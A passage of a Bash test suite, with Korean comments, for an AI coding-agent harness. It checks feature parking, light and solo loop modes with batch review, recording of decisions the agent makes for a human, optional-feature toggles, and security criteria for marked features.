  assert_eq "$(jq -r '.features[0].parked.reason' .harness/features.json)" "interrupted"
  assert_contains "$(field_of x lastFailure)" "음수에서 틀린다" "(반려 사유는 그대로)"
  assert_eq "$(h feature preflight --json | jq -r .ok)" "true"
  assert_contains "$(cat .harness/runs/report.md)" "루프가 끝날 때 트리에 남은 시도를 보관했다: x"
  h feature start x >/dev/null 2>&1
  assert_eq "$(cat src/x.js)" "export const x = 1;" "(다음 구현을 시작할 때 되살린다)"
}

# stuck(사람이 대조표를 제출할 수 있다)으로 끝나면 건드리지 않는다
test_loop_end_keeps_attempt_when_stuck() {
  add_feature x "엑스" 'test -f src/x.js'
  h feature start x >/dev/null
  echo 'export const x = 1;' > src/x.js
  h feature verify x >/dev/null 2>&1
  h trace report --stop-reason stuck >/dev/null 2>&1
  assert_eq "$(status_of x)" "verified"
  assert_eq "$(cat src/x.js)" "export const x = 1;"
}

# ── 경량 모드 (loop.mode: light) ──────────────────────────────────
use_light_mode() { jq '.loop = ((.loop // {}) + {mode: "light"})' .harness/project.json > p && mv p .harness/project.json; }

# 묶음 검증을 문맥 예산으로 나눈다(context-budget R4): 지난 실행의 검증자 문맥(기능 라벨이면 그 최대, "묶음 검증(n)" 이면 최대 ÷ n)으로
#   한 번에 맡길 기능 수를 정해 사전 점검이 넘긴다(잰 기록이 없으면 나누지 않는다). 나눈 검증은 --ids 로 그 기능만 보고 그 기능만 제출한다
test_batch_review_splits_by_measured_review_context() {
  use_light_mode && git commit -qam "경량"
  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  add_feature mul "곱하기" 'grep -q "const mul" src/math.js'
  assert_eq "$(h feature preflight --json | jq -c 'has("reviewChunk")')" "false" "(잰 기록이 없으면 나누지 않는다)"
  jq -cn '{ts: "2026-12-29T00:00:00Z", event: "loop-usage", available: true,
           workers: [{label: "묶음 검증(4)", role: "harness-reviewer", peakContext: 600000}, {label: "검증:x#1", role: "harness-browser-reviewer", feature: "x", peakContext: 140000}]}' >> .harness/trace.jsonl
  assert_eq "$(h feature preflight --json | jq -r .reviewChunk)" "2" "(기능당 150K · 140K → p75 150K, 400K ÷ 150K = 2)"
  echo 'export const sub = (a, b) => a - b;' >> src/math.js; h feature record sub >/dev/null 2>&1
  echo 'export const mul = (a, b) => a * b;' >> src/math.js; h feature record mul >/dev/null 2>&1
  local prompt
  prompt="$(h prompt review --batch --mode loop --ids mul)"
  assert_contains "$prompt" "# 기능 mul"
  assert_not_contains "$prompt" "# 기능 sub" "(--ids 밖의 기능은 싣지 않는다)"
  assert_eq "$(h prompt review --batch --mode loop --ids mul --json | jq -c .ids)" '["mul"]'
  mkdir -p .harness/verdicts
  full_checklist mul > .harness/verdicts/mul.json
  assert_eq "$(h feature review-batch --json --ids mul | jq -c '[.reviews[] | [.id, .result]]')" '[["mul","approve"]]' "(sub 은 대조표가 없어도 missing 으로 세지 않는다 — 다음 묶음 몫)"
  assert_eq "$(field_of sub unreviewed)" "true"
  assert_exit 2 bash "$HARNESS" prompt review --batch --ids 'a;b'
}

# 게이트만 통과하면 검토 전으로 기록하고, 루프 끝 묶음 검증이 승인하면 표시를 지우고 반려하면 다시 연다
test_light_mode_records_gated_feature_and_batch_review_settles_it() {
  use_light_mode && git commit -qam "경량"
  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  add_feature mul "곱하기" 'grep -q "const mul" src/math.js'
  assert_exit 1 h feature record sub "(게이트를 통과하지 못하면 기록하지 않는다 — 기록이 게이트를 돌린다)"
  assert_eq "$(status_of sub),$(field_of sub attempts)" "pending,1"
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  assert_exit 0 h feature record sub
  assert_eq "$(status_of sub),$(field_of sub unreviewed)" "passing,true"
  assert_contains "$(git log -1 --format=%s)" "feat(sub)"
  echo 'export const mul = (a, b) => a * b;' >> src/math.js
  h feature record mul >/dev/null 2>&1
  local prompt
  prompt="$(h prompt review --batch --mode loop)"
  assert_contains "$prompt" "# 기능 sub"
  assert_contains "$prompt" "# 기능 mul"
  assert_contains "$prompt" "(기준: 위 '기준 묶음 1' 과 같다)" "(같은 기준은 한 번만 싣는다)"
  assert_contains "$prompt" "+export const mul = (a, b) => a * b;" "(기록한 변경의 diff)"
  assert_contains "$prompt" "제출은 루프가 그 파일들로 한다"
  assert_contains "$(CLAUDE_PROJECT_DIR="$PWD" h hook session < /dev/null 2>/dev/null)" "검토 전(경량 모드 — 루프 끝 묶음 검증): sub, mul"
  mkdir -p .harness/verdicts
  full_checklist sub > .harness/verdicts/sub.json
  full_checklist mul REQ > .harness/verdicts/mul.json
  assert_eq "$(h feature review-batch --json | jq -c '[.reviews[] | [.id, .result]]')" '[["sub","approve"],["mul","reject"]]'
  assert_eq "$(field_of sub unreviewed)" "null"
  assert_eq "$(status_of mul),$(field_of mul attempts)" "pending,1"
  assert_contains "$(h feature brief mul)" "리뷰 반려(기록 뒤 검증): REQ"
  assert_eq "$(h feature review-batch --json | jq -c .reviews)" "[]"
  # 반려된 기능의 코드는 기준선(커밋)에 기록돼 있다 — park 가 보관할 "기록 전 변경" 이 없다. 그렇다고 사실대로 알리고 쓸 길을 준다(현장 보고 Z2)
  local park
  park="$(h feature park mul --dry-run 2>&1 || true)"
  assert_contains "$park" "경량 모드로 기록된 뒤 반려됐다"
  assert_contains "$park" "feature move mul --first"
  assert_not_contains "$park" "이 트리에 그 기능의 변경이 없다" "(코드는 트리에 있다 — 틀린 안내를 하지 않는다)"
}

# 경량 모드에서도 기존 코드로 이미 충족된 기능은 변경 없이 기록하고, 묶음 검증에 "바뀐 파일 없음" 을 알린다(docs/troubleshooting/T23)
test_light_mode_records_already_satisfied_feature() {
  use_light_mode && git commit -qam "경량"
  add_feature init "뼈대" 'test -f src/math.js'
  assert_exit 0 h feature record init
  assert_eq "$(status_of init),$(field_of init unreviewed)" "passing,true"
  local prompt
  prompt="$(h prompt review --batch --mode loop)"
  assert_contains "$prompt" "## 바뀐 파일 없음 (기록한 변경)"
  assert_contains "$prompt" "diff 가 없다고 승인하지 않는다"
}

# 커밋 없이 운용하면 기록이 범위 적기를 함께 한다(--files). 구현 지시문에 게이트 · 범위 · 테스트 규칙이 들어간다
test_light_mode_ledger_records_with_files_and_prompt_rules() {
  use_ledger_mode; use_light_mode
  add_feature x "엑스" 'test -f src/x.js'
  h feature preflight >/dev/null 2>&1
  local brief
  brief="$(h feature start x --mode light)"
  assert_contains "$brief" "게이트는 네가 돌린다. 다 만들면 \`.harness/bin/harness feature verify x\`"
  assert_contains "$brief" "verify 전에 바꾼 파일을 범위로 적는다"
  assert_contains "$brief" "테스트 코드는 acceptance 가 요구하는 것과, 핵심 규칙"
  echo 'export const x = 1;' > src/x.js
  assert_exit 0 h feature record x --files src/x.js
  assert_eq "$(status_of x),$(field_of x unreviewed)" "passing,true"
  assert_eq "$(git show "$(jq -r .tree .harness/baseline.json):src/x.js")" "export const x = 1;"
}

test_preflight_checks_loop_mode() {
  jq '.loop = ((.loop // {}) + {mode: "light", parallel: 2})' .harness/project.json > p && mv p .harness/project.json
  local out
  out="$(h feature preflight --json)"
  assert_eq "$(jq -r .mode <<<"$out")" "light"
  assert_contains "$(jq -r '.notes | join(" ")' <<<"$out")" "경량 모드(loop.mode: light)는 순차로 돈다"
  jq '.loop.mode = "fast"' .harness/project.json > p && mv p .harness/project.json
  assert_contains "$(h feature preflight --json | jq -r '.problems | join(" ")')" "loop.mode 는 비우거나(표준) light(경량) · solo(단독) 다: fast"
}

# ── 단독 모드 (loop.mode: solo — docs/design/solo-mode.md) ─────────────────
# 사전 점검이 묶음 크기를 내고, 기록은 경량처럼 게이트를 돌려 검토 전으로 남긴다
test_solo_mode_preflight_and_record() {
  jq '.loop = ((.loop // {}) + {mode: "solo", soloBatch: 3, parallel: 2})' .harness/project.json > p && mv p .harness/project.json
  git commit -qam "단독"
  local out
  out="$(h feature preflight --json)"
  assert_eq "$(jq -c '[.mode, .soloBatch]' <<<"$out")" '["solo",3]'
  assert_contains "$(jq -r '.notes | join(" ")' <<<"$out")" "단독 모드(loop.mode: solo)는 순차로 돈다"
  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  assert_exit 1 h feature record sub "(게이트를 통과하지 못하면 기록하지 않는다)"
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  assert_exit 0 h feature record sub
  assert_eq "$(status_of sub),$(field_of sub unreviewed)" "passing,true"
  jq '.loop.soloBatch = 0' .harness/project.json > p && mv p .harness/project.json
  assert_contains "$(h feature preflight --json | jq -r '.problems | join(" ")')" "loop.soloBatch 는 auto 또는 1 이상의 정수다"
}

# 단독 구현자의 기능 지시: 세션 지시의 기준 버전과 같으면 기준 본문 · 규칙을 다시 싣지 않고, 다르면(보안 기능) 기준을 싣는다(D5)
test_solo_feature_prompt_repeats_criteria_only_when_version_differs() {
  jq '.loop = ((.loop // {}) + {mode: "solo"}) | .review.securityCriteria = ["security-backend.md"]' .harness/project.json > p && mv p .harness/project.json
  git commit -qam "단독"
  add_feature plain "목록" 'true'
  h feature add --id login --desc "로그인" --acceptance true --security "인증 — 비밀번호" >/dev/null
  local session seen brief
  session="$(h prompt solo --json)"
  seen="$(jq -r .criteriaVersion <<<"$session")"
  assert_eq "$(jq -r .limit <<<"$session")" "1" "(기본 auto — 잰 기록이 없으면 1, context-budget D3)"
  assert_not_contains "$(jq -r .prompt <<<"$session")" "## S1." "(세션 지시는 보안 기준을 뺀다)"
  assert_contains "$(jq -r .prompt <<<"$session")" "feature start <id> --mode solo --criteria-seen $seen"
  brief="$(h prompt implement plain --mode solo --criteria-seen "$seen")"
  assert_contains "$brief" "품질 기준: 세션 지시의 기준(버전 $seen)과 같다."
  assert_not_contains "$brief" "# 품질 기준 ("
  assert_not_contains "$brief" "판단 — 사람 대신" "(규칙은 세션 지시에 한 번)"
  brief="$(h prompt implement login --mode solo --criteria-seen "$seen")"
  assert_contains "$brief" "이 기능의 품질 기준은 세션 지시(버전 $seen)와 다르다"
  assert_contains "$brief" "## S1."
  assert_exit 2 h prompt solo --limit 0
}

# ── 사람 대신 정하기 (loop.decisions — docs/design/assumed-decisions.md) ──────
# 기본은 assume: 정하고 남기는 규칙 · 되돌릴 수 없는 것은 묻는 목록. ask 면 예전 판단 요청 규칙
test_decisions_assume_is_default_and_ask_restores_old_rule() {
  add_feature x "엑스" 'true'
  local brief
  brief="$(h prompt implement x)"
  assert_contains "$brief" "판단 — 사람 대신 정하고 남긴다"
  assert_contains "$brief" "feature assume x --question"
  assert_contains "$brief" "다음은 정하지 않고 묻는다: 데이터를 지우거나"
  assert_contains "$brief" "needsDecision=true"
  # 먼저 찾기 — 찾으면 알 수 있는 것은 판단이 아니다(두 모드 모두, 판단 절보다 앞, research/autonomous-decisions.md)
  assert_contains "$brief" "먼저 찾는다 — 찾으면 알 수 있는 것은 판단이 아니다"
  assert_contains "$brief" "feature list --json --fields id,description"
  assert_eq "$(( $(grep -n '먼저 찾는다 —' <<<"$brief" | cut -d: -f1) < $(grep -n '판단 — 사람 대신' <<<"$brief" | cut -d: -f1) ))" "1" "(먼저 찾기가 판단 절보다 앞)"
  jq '.loop.decisions = "ask"' .harness/project.json > p && mv p .harness/project.json
  brief="$(h prompt implement x)"
  assert_contains "$brief" "판단 요청"
  assert_contains "$brief" "먼저 찾는다 — 찾으면 알 수 있는 것은 판단이 아니다"
  assert_not_contains "$brief" "feature assume"
  jq '.loop.decisions = "maybe"' .harness/project.json > p && mv p .harness/project.json
  assert_contains "$(h feature preflight --json | jq -r '.problems | join(" ")')" "loop.decisions 는 assume"
}

# 가정은 기능을 멈추지 않고 남는다 → 검증 · 다음 구현 · 상태 줄이 본다. 사람은 받아들이거나(--accept) 바꾼다(--answer, 통과한 기능은 다시 연다)
test_assume_records_and_decide_accepts_or_replaces() {
  add_feature x "엑스" 'true'
  add_feature y "와이" 'grep -q "const y" src/math.js'
  assert_exit 0 h feature assume x --question "정렬" --choice "만든 순서" --why "요구에 없다"
  h feature assume x --question "정렬" --choice "이름순" >/dev/null
  assert_eq "$(jq -c '[.features[] | select(.id == "x") | .assumptions[] | [.question, .choice]]' .harness/features.json)" '[["정렬","이름순"]]' "(같은 질문은 마지막 것)"
  assert_eq "$(status_of x)" "pending" "(기능은 멈추지 않는다)"
  assert_eq "$(jq -r 'select(.event == "assume") | .choice' .harness/trace.jsonl | tail -1)" "이름순"
  assert_contains "$(h prompt review x)" "## 구현자가 사람 대신 정한 것"
  assert_contains "$(h prompt review x)" "찾으면 알 수 있는 것(저장소에 있는 같은 것의 표현 · 다른 기능의 설명)과 다르게 정했는데 이유가 없으면"
  assert_contains "$(h prompt implement x)" "[앞 시도에서 사람 대신 정한 것"
  # 사람 대신 정한 것은 할 일이 아니라 참고다(0.3.28) — 상태 줄은 세기만 하고 attention 을 켜지 않는다, 보고서는 "사람이 할 일" 밖 참고 절
  assert_contains "$(h feature status --line)" "대신 정함 1"
  assert_eq "$(h feature status --line --json | jq -r .attention)" "false" "(참고는 사람을 부르지 않는다)"
  h trace report --stop-reason all-done >/dev/null 2>&1
  assert_contains "$(sed -n '/^## 대신 정한 것 — 참고/,$p' .harness/runs/report.md)" "- x: 정렬 → 이름순"
  assert_not_contains "$(sed -n '/^## 사람이 할 일/,/^## 대신 정한 것/p' .harness/runs/report.md)" "x: 정렬"
  assert_exit 0 h feature decide x --accept
  assert_eq "$(field_of x assumptions)" "null"
  assert_eq "$(jq -c '[.features[] | select(.id == "x") | .decisions[] | [.question, .answer]]' .harness/features.json)" '[["정렬","이름순"]]'
  assert_exit 2 h feature decide x --accept "(확인할 가정이 없다)"
  assert_exit 2 h feature decide x --answer "아무거나" "(가정도 판단 대기도 없다)"
  # 통과한 기능의 가정을 바꾸면 다시 연다 — 코드가 가정대로 기록돼 있다
  h feature assume y --question "색" --choice "파랑" >/dev/null
  echo 'export const y = 1;' >> src/math.js
  pass_feature y
  assert_eq "$(status_of y)" "passing"
  assert_exit 0 h feature decide y --answer "빨강"
  assert_eq "$(status_of y),$(field_of y attempts),$(field_of y assumptions)" "pending,0,null"
  assert_contains "$(field_of y lastFailure)" "사람이 구현자가 정한 것을 바꿨다"
  assert_contains "$(h prompt implement y)" "색 (구현자가 고른 것: 파랑) → 빨강"
  assert_exit 2 h feature assume y --question "q" "(고른 것이 없으면 남기지 않는다)"
}

# 표준 모드는 그대로 — 검토를 받아야 기록한다
test_standard_mode_still_records_only_after_review() {
  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  h feature verify sub >/dev/null 2>&1
  assert_exit 2 h feature record sub
  assert_eq "$(status_of sub)" "verified"
}

# 임시 파일은 늘 $TMPDIR 아래 — macOS 의 mktemp 는 템플릿이 없으면 TMPDIR 을 보지 않아 샌드박스 안에서 실패했다(트러블슈팅 T3)
test_temp_files_follow_tmpdir() {
  local dir
  dir="$(mktemp -d)"
  assert_contains "$(TMPDIR="$dir" bash -c 'source "$1/lib/common.sh"; temp_file' _ "$ROOT")" "$dir/harness."
  rm -rf "$dir"
  assert_eq "$(grep -rn 'mktemp' "$ROOT/bin" "$ROOT/commands" "$ROOT/lib" | grep -v 'XXXXXX' | grep -v '^[^:]*:[0-9]*: *#' | wc -l | tr -d ' ')" "0" \
    "(코어는 템플릿 없는 mktemp 를 쓰지 않는다 — temp_file)"
}

# 임시 파일을 못 만들면 작업 트리를 되돌리지 않는다 — 원장 백업 없이 reset 하면 실패 기록 · 상태가 HEAD 의 옛 원장으로 덮였다(트러블슈팅 T4)
test_park_does_not_reset_without_ledger_backup() {
  add_feature x "엑스" 'test -f src/x.js'
  h feature start x >/dev/null
  echo 'export const x = 1;' > src/x.js
  h feature review x --reject --reason "앞 시도" >/dev/null 2>&1 || true
  h feature ask x --question "q" >/dev/null 2>&1 || true
  git checkout -q -- .harness/features.json 2>/dev/null; h feature start x >/dev/null 2>&1
  echo 'export const x = 2;' > src/x.js
  local before
  before="$(jq -c '.features[0] | {status, implementedUnder: (.implementedUnder != null)}' .harness/features.json)"
  assert_exit 3 env TMPDIR=/nonexistent-harness-tmp bash "$HARNESS" feature park x
  assert_eq "$(cat src/x.js)" "export const x = 2;" "(변경은 트리에 그대로)"
  assert_eq "$(jq -c '.features[0] | {status, implementedUnder: (.implementedUnder != null)}' .harness/features.json)" "$before" "(원장도 그대로)"
}

# 디자인 참고 자료(design.references): 설계는 그중에서 골라 적고, 구현자 · 검증자는 그 값만 쓴다. Figma 가 있으면 Figma 가 먼저
test_design_references_reach_design_implement_and_review() {
  add_feature ui "화면" 'true'
  assert_not_contains "$(h prompt implement ui)" "디자인 참고" "(설정이 없으면 싣지 않는다)"
  local lib
  lib="$(mktemp -d)"
  echo "# 팔레트" > "$lib/palettes.md"
  jq --arg p "$lib/palettes.md" '.design.references = [$p, "~/no-such-harness-ref.md"]' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  assert_contains "$(h design criteria)" "# 디자인 참고 자료 (design.references)"
  # 원장에 적힌 그대로와 비교한다 — Windows Git Bash 는 jq.exe 에 넘기는 /tmp/… 인자를 C:/… 로 바꿔 적는다(Windows CI)
  assert_contains "$(h design criteria)" "- $(jq -r '.design.references[0]' .harness/project.json)"
  assert_contains "$(h prompt implement ui)" "[디자인 참고 — 화면을 만들거나 바꿀 때] Figma · Claude Design 화면이 있으면 그것이 먼저다"
  assert_contains "$(h prompt implement ui)" "- $HOME/no-such-harness-ref.md" "(~ 는 홈 폴더로 편다)"
  assert_contains "$(h review --context ui)" "## 디자인 참고"
  assert_contains "$(h feature preflight --json | jq -r '.notes | join(" ")')" "design.references 의 파일이 없다: $HOME/no-such-harness-ref.md"
  rm -rf "$lib"
}

# ── 선택 기능 안내 (harness options) ─────────────────────────────────
# 기본으로 꺼 둔 기능은 있는 줄도 모르게 된다 — 무엇 · 왜 꺼짐 · 켜는 법을 하네스가 알려 준다
test_options_lists_off_features_with_reasons() {
  local out
  out="$(h options)"
  assert_contains "$out" "[꺼짐] 샌드박스 루프 (sandbox)"
  assert_contains "$out" "왜 기본은 꺼짐: Windows · WSL1"
  assert_contains "$out" "켜기: harness options on light"
  assert_contains "$out" "켜기: harness options on usage-budget 30" "(값이 필요한 기능은 예를 보여 준다)"
  assert_eq "$(h options --json | jq -r 'map(.id) | join(",")')" "sandbox,light,solo,parallel,usage-budget,tests-per-feature,flow-docs,design-references,runtime,loop-isolation"
  assert_eq "$(h options --json | jq '[.[] | select(.enabled)] | length')" "0" "(기본은 모두 꺼짐)"
}

test_options_on_off_writes_project_config() {
  local before
  before="$(jq -S 'with_entries(select(.value != {}))' .harness/project.json)"
  h options on sandbox >/dev/null
  h options on light >/dev/null
  h options on parallel 3 >/dev/null
  h options on usage-budget 30 >/dev/null
  h options on design-references "~/a.md, docs/b.md" >/dev/null
  assert_contains "$(h options on tests-per-feature)" "⚠️ 켰지만 지금은 쓰이지 않는다: 전체 테스트 명령(build.testCommand)이 어디에도 없다"
  assert_eq "$(jq -c '{s: .loop.headless.sandbox.enabled, m: .loop.mode, p: .loop.parallel, u: .loop.usageBudgetPercent, r: .design.references, t: .build.testCommandWhen}' .harness/project.json)" \
    '{"s":true,"m":"light","p":3,"u":30,"r":["~/a.md","docs/b.md"],"t":"verify"}'
  assert_contains "$(h options)" "[켜짐] 병렬 구현 (parallel) — 지금: 3"
  assert_contains "$(h options)" "경량 모드가 켜져 있어 순차로 돈다" "(경량 모드가 켜져 있으면 병렬은 쓰이지 않는다고 알린다)"
  assert_exit 2 h options on parallel 1
  assert_exit 2 h options on usage-budget
  assert_contains "$(h options on usage-budget 2>&1)" "예: harness options on usage-budget 30"
  assert_exit 2 h options on light extra
  assert_exit 2 h options on nope
  local id
  for id in sandbox light parallel usage-budget design-references tests-per-feature; do h options off "$id" >/dev/null; done
  assert_eq "$(jq -S 'with_entries(select(.value != {}))' .harness/project.json)" "$before" "(끄면 지운다 — 빈 껍데기를 남기지 않는다. init 이 둔 빈 build 도 함께 지워진다)"
  printf '%s\n' "$$" > .harness/loop.lock
  assert_exit 2 h options on light "(loop run 이 도는 중에는 바꾸지 않는다)"
  rm -f .harness/loop.lock
}

# 경량 · 단독은 같은 설정(loop.mode)을 쓴다 — 하나를 켜면 다른 쪽은 꺼지고, 꺼진 쪽을 끄는 명령이 켜진 쪽을 지우지 않는다
#   (단독 모드를 선택 기능 목록에 넣기 전에는 단독인데 "꺼짐: 경량 모드" 만 보였고, off light 가 loop.mode 를 지웠다)
test_options_light_and_solo_share_loop_mode() {
  h options on solo >/dev/null
  assert_eq "$(jq -r .loop.mode .harness/project.json)" "solo"
  assert_contains "$(h feature status --line)" "켜짐: 단독 모드"
  assert_contains "$(h feature preflight --json | jq -r '.notes[0]')" "선택 기능 — 켜짐: 단독 모드"
  assert_contains "$(h options off light)" "이미 꺼져 있다: 경량 모드 — 지금 loop.mode = \"solo\""
  assert_eq "$(jq -r .loop.mode .harness/project.json)" "solo" "(꺼진 경량을 끄는 명령이 단독을 지우지 않는다)"
  h options on light >/dev/null
  assert_eq "$(h options --json | jq -c '[.[] | select(.id == "light" or .id == "solo") | .enabled]')" "[true,false]"
  h options off light >/dev/null
  assert_eq "$(jq -c '.loop.mode // null' .harness/project.json)" "null"
}

test_options_warn_when_enabled_feature_cannot_run() {
  local bin
  bin="$(fake_platform MINGW64_NT-10.0)"   # 지원하지 않는 OS — 리눅스로 흉내 내면 CI 기계에 깔린 bubblewrap 을 찾아 버린다
  assert_contains "$(PATH="$bin:$PATH" h options on sandbox)" "⚠️ 켰지만 지금은 쓰이지 않는다: 이 OS(MINGW64_NT-10.0)에서는 샌드박스를 켤 수 없다"
  assert_contains "$(PATH="$bin:$PATH" h options)" "⚠️ 이 기계 · 설정: 이 OS(MINGW64_NT-10.0)에서는 샌드박스를 켤 수 없다"
  assert_contains "$(h options)" "찍을 화면 명령(runtime.screens)이 없다" "(이 프리셋에는 실행 렌즈가 찍을 화면이 없다)"
  rm -rf "$bin"
}

test_options_state_reaches_session_preflight_and_init() {
  h options on light >/dev/null
  assert_contains "$(CLAUDE_PROJECT_DIR="$PWD" h hook session < /dev/null | jq -r .hookSpecificOutput.additionalContext)" \
    "선택 기능 — 켜짐: 경량 모드 / 꺼짐: 샌드박스 루프 · 단독 모드 · 병렬 구현"
  assert_contains "$(h feature preflight --json | jq -r '.notes[0]')" "선택 기능 — 켜짐: 경량 모드" "(루프는 어떤 방식으로 도는지 첫 줄에 알린다)"
  rm -rf .harness .claude .gitignore
  assert_contains "$(h init --no-git-hooks 2>&1)" "선택 기능 — 기본은 꺼져 있다: 샌드박스 루프 · 경량 모드"
}

# 빌드 · 실행 렌즈 설정은 워크스페이스마다 따로다(루트 값을 물려받지 않는다). 선택 기능 안내도 워크스페이스마다 읽고 쓴다.
#   경량 모드는 기능마다 검증자가 없어, 전체 테스트가 루프 끝에만 도는 곳이 있으면 알린다(현장 보고 X1: 다른 기능의 테스트를 깬
#   변경 셋이 루프 끝 묶음 검증까지 숨었다 — 이미 있던 build.testCommandWhen 을 하네스가 알리지 않았다)
test_options_per_workspace_settings_and_light_advice() {
  make_workspace_project
  ws_patch '.workspaces[1].overrides.build.testCommand = "npm run test"'
  assert_eq "$(h options --json | jq -c '.[] | select(.id == "tests-per-feature") | {enabled, current, missing}')" \
    '{"enabled":false,"current":[],"missing":["server","web"]}'
  h options on light >/dev/null
  local note
  note="$(h feature preflight --json | jq -r '.notes[0]')"
  assert_contains "$note" "⚠️ 경량 모드: 기능마다 검증자가 없는데 전체 테스트는 루프 끝에만 돈다"
  assert_contains "$note" "꺼진 곳: server · web. 켜기: harness options on tests-per-feature server,web"
  assert_contains "$(h options on tests-per-feature web)" "아직 꺼진 곳: server"
  assert_eq "$(jq -c '[.workspaces[] | .overrides.build.testCommandWhen // null]' .harness/project.json)" '[null,"verify"]'
  assert_eq "$(jq -c '.build.testCommandWhen // null' .harness/project.json)" 'null' "(루트에 적지 않는다 — 워크스페이스에 닿지 않는다)"
  assert_contains "$(h options)" "[켜짐] 기능마다 전체 테스트 (tests-per-feature) — 켜진 곳: web / 꺼진 곳: server"
  note="$(h feature preflight --json | jq -r '.notes[0]')"
  assert_contains "$note" "켜짐: 경량 모드 · 기능마다 전체 테스트(web)" "(일부만 켜져 있으면 어디서 도는지 적는다)"
  assert_contains "$note" "꺼진 곳: server. 켜기: harness options on tests-per-feature server"
  h options on tests-per-feature >/dev/null   # 빼면 꺼진 곳 모두
  assert_not_contains "$(h feature preflight --json | jq -r '.notes[0]')" "⚠️ 경량 모드"
  assert_exit 2 h options on tests-per-feature "(켤 곳이 남지 않았다)"
  assert_exit 2 h options on tests-per-feature nope "(없는 워크스페이스)"
  h options off tests-per-feature server >/dev/null
  assert_eq "$(jq -c '[.workspaces[] | .overrides.build.testCommandWhen // null]' .harness/project.json)" '[null,"verify"]'
  # 실행 렌즈도 워크스페이스마다 — 찍을 화면이 있는 곳(nextjs 의 web)에만 켠다
  h options on runtime >/dev/null
  assert_eq "$(jq -c '[.workspaces[] | .overrides.runtime.enabled // null]' .harness/project.json)" '[null,true]'
  h options off runtime >/dev/null
  assert_eq "$(jq -c '[.workspaces[] | .overrides.runtime // null]' .harness/project.json)" '[null,null]' "(빈 껍데기를 남기지 않는다)"
}

# ── 보안 기준은 보안이 필요한 기능에만 (docs/design/security-criteria.md) ──────────
#   보안 기준(S1~)은 표시된 기능의 구현 · 검증 지시문과 대조표에만 실린다. 무관한 기능의 지시문은 한 바이트도 늘지 않는다
test_security_criteria_only_for_marked_features() {
  add_feature plain "목록" 'true'
  local before
  before="$(h prompt implement plain)"
  jq '.review.securityCriteria = ["security-backend.md"]' .harness/project.json > p && mv p .harness/project.json
  git commit -qam "보안 기준"
  h feature add --id login --desc "로그인" --acceptance true --security "인증 — 비밀번호 · 세션" >/dev/null
  assert_eq "$(h prompt implement plain)" "$before" "(무관한 기능의 지시문은 그대로다)"
  local brief
  brief="$(h prompt implement login)"
  assert_contains "$brief" "## S1."
  assert_contains "$brief" "[보안 대상] 인증 — 비밀번호 · 세션"
  assert_contains "$(h prompt review login)" "- S1:"
  assert_not_contains "$(h prompt review plain)" "- S1:"
  assert_contains "$(h criteria list)" "S1" "(기능 없이 보면 있는 기준을 모두 보인다)"
  assert_contains "$(h feature list)" "[보안]"
  # 대조표 판정도 같은 목록이다 — 보안 대상은 S 항목까지 채워야 승인되고, 무관한 기능은 S 항목 없이 승인된다
  #   (범위 없는 기능 둘을 한 트리에서 판정하지 않게 하나씩 판정하고 되돌린다)
  mkdir -p .harness/verdicts
  h feature verify login >/dev/null 2>&1
  full_checklist login > .harness/verdicts/login.json
  assert_contains "$(cat .harness/verdicts/login.json)" '"S1"'
  assert_exit 0 h feature review login --verdict-file .harness/verdicts/login.json
  h feature reset login >/dev/null 2>&1
  h feature verify plain >/dev/null 2>&1
  full_checklist plain > .harness/verdicts/plain.json
  assert_not_contains "$(cat .harness/verdicts/plain.json)" '"S1"'
  assert_exit 0 h feature review plain --verdict-file .harness/verdicts/plain.json
  assert_exit 2 h feature add --id x --desc x --acceptance true --security "" "(이유 없이 표시하지 않는다)"
}

# 표시를 빠뜨려도, 보안 파일(review.securityGlobs)을 바꾼 기능은 게이트 통과 때 보안 대상이 된다
test_gate_marks_security_when_risky_files_change() {
  # 안전망은 보안 글롭(review.securityGlobs)을 본다 — 사람 승인용 위험 파일(approval.riskGlobs)에는 마이그레이션처럼
  #   되돌리기 어려울 뿐 보안과 무관한 것이 섞여 있다
  jq '.review.securityGlobs = ["*auth*"] | .approval.riskGlobs = ["*migration*"] | .review.securityCriteria = ["security-backend.md"]' \
    .harness/project.json > p && mv p .harness/project.json
  git commit -qam "보안 글롭"
  add_feature login "로그인" 'test -f src/auth.js'
  echo 'export const login = () => true;' > src/auth.js
  assert_contains "$(h feature verify login)" "보안 대상으로 표시했다"
  assert_eq "$(jq -r '.features[] | select(.id == "login") | .security.by' .harness/features.json)" "보안 파일"
  assert_contains "$(h prompt review login)" "- S1:" "(검증자는 보안 항목을 본다)"
  git checkout -q -- . 2>/dev/null; rm -f src/auth.js
  add_feature mig "스키마" 'test -f src/migration_1.sql'
  echo 'alter table t add c int;' > src/migration_1.sql
  h feature verify mig >/dev/null 2>&1
  assert_eq "$(jq -r '.features[] | select(.id == "mig") | .security // "없음"' .harness/features.json)" "없음" \
    "(되돌리기 어려운 파일이라도 보안 파일이 아니면 표시하지 않는다)"
}

# 보안 칸에 항목을 고르면 그 항목만 붙는다 — 쓰지 않는 항목의 기준 · 시험을 반복하지 않는다
test_security_items_limit_criteria() {
  jq '.review.securityCriteria = ["security-backend.md"]' .harness/project.json > p && mv p .harness/project.json
  git commit -qam "보안 기준"
  h feature add --id edit-record --desc "기록 고치기" --acceptance true --security "S2, S4 — 남의 기록을 고친다" >/dev/null
  assert_eq "$(jq -c '.features[0].security' .harness/features.json)" '{"by":"사람","reason":"남의 기록을 고친다","items":["S2","S4"]}'
  local brief review
  brief="$(h prompt implement edit-record)"
  assert_contains "$brief" "## S2."
  assert_contains "$brief" "## S4."
  assert_not_contains "$brief" "## S1." "(고르지 않은 항목은 싣지 않는다)"
  assert_contains "$brief" "이미 있는 공용 장치" "(다른 기능이 시험한 장치는 다시 시험하지 않는다)"
  review="$(h prompt review edit-record)"
  assert_contains "$review" "- S2:"
  assert_not_contains "$review" "- S3:"
  assert_exit 2 h feature add --id x --desc x --acceptance true --security "S99 — 없는 항목"
  # 있는 항목을 알려 준다 — BSD paste 는 - 가 없으면 표준 입력을 읽지 않아 macOS 에서 목록이 비었다
  assert_contains "$(h feature add --id x --desc x --acceptance true --security "S99 — 없는 항목" 2>&1)" "있는 것: S1 S2"
  # 항목을 적지 않으면 그 스택의 보안 항목 모두
